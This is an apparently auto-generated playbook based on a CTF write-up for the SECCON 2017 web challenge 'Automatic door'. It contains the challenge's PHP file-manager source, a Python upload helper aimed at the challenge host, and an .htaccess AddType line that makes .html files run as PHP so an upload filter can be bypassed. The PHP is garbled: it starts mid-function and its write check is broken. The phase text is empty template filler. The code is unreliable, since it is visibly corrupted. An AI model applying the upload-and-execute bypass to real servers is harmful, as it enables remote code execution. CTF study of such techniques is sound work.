# Automatic door (Web, 500p)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-39E3E6181E7550A9`
> Repository: p4-team/ctf
> Original path: 2017-12-09-seccon-quals/web_automatic/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-12-09-seccon-quals/web_automatic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2017 12 09 Seccon Quals
**Difficulty:** 

## Description

Public 2017 12 09 seccon quals write-up for Automatic door (Web, 500p).

## Concept

Public 2017 12 09 seccon quals write-up for Automatic door (Web, 500p).

## Objective

Reproduce the documented solution for Automatic door (Web, 500p) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
getSize();
        }
    }
    return $bytestotal;
}

if (isset($_GET['action'])) {
    if ($_GET['action'] == 'pwd') {
        echo $d;

        exit;
    }
    else if ($_GET['action'] == 'phpinfo') {
        phpinfo();

        exit;
    }
    else if ($_GET['action'] == 'read') {
        $f = $_GET['filename'];
        if (read_ok($f))
            echo file_get_contents($d . $f);
        else
            echo $fail;

        exit;
    } else if ($_GET['action'] == 'write') {
        $f = $_GET['filename'];
        if (write_ok($f) && strstr($f, 'ph') === FALSE && $_FILES['file']['size']  10000) {
            rmdir($d);
        }

        exit;
    } else if ($_GET['action'] == 'delete') {
        $f = $_GET['filename'];
        if (write_ok($f))
            print_r(unlink($d . $f));
        else
            echo $fail;

        exit;
    }
}

highlight_file(__FILE__);
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
def upload_file(filename):
    with codecs.open(filename, "r") as f:
        res = requests.post(
            "http://automatic_door.pwn.seccon.jp/0b503d0caf712352fc200bc5332c4f95/?action=write&filename=" + filename,
            files={"file": f})
        print(res.text)
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** AddType application/x-httpd-php .html .htm

## Source

- Repository: `p4-team/ctf`
- Path: `2017-12-09-seccon-quals/web_automatic/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-12-09-seccon-quals/web_automatic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
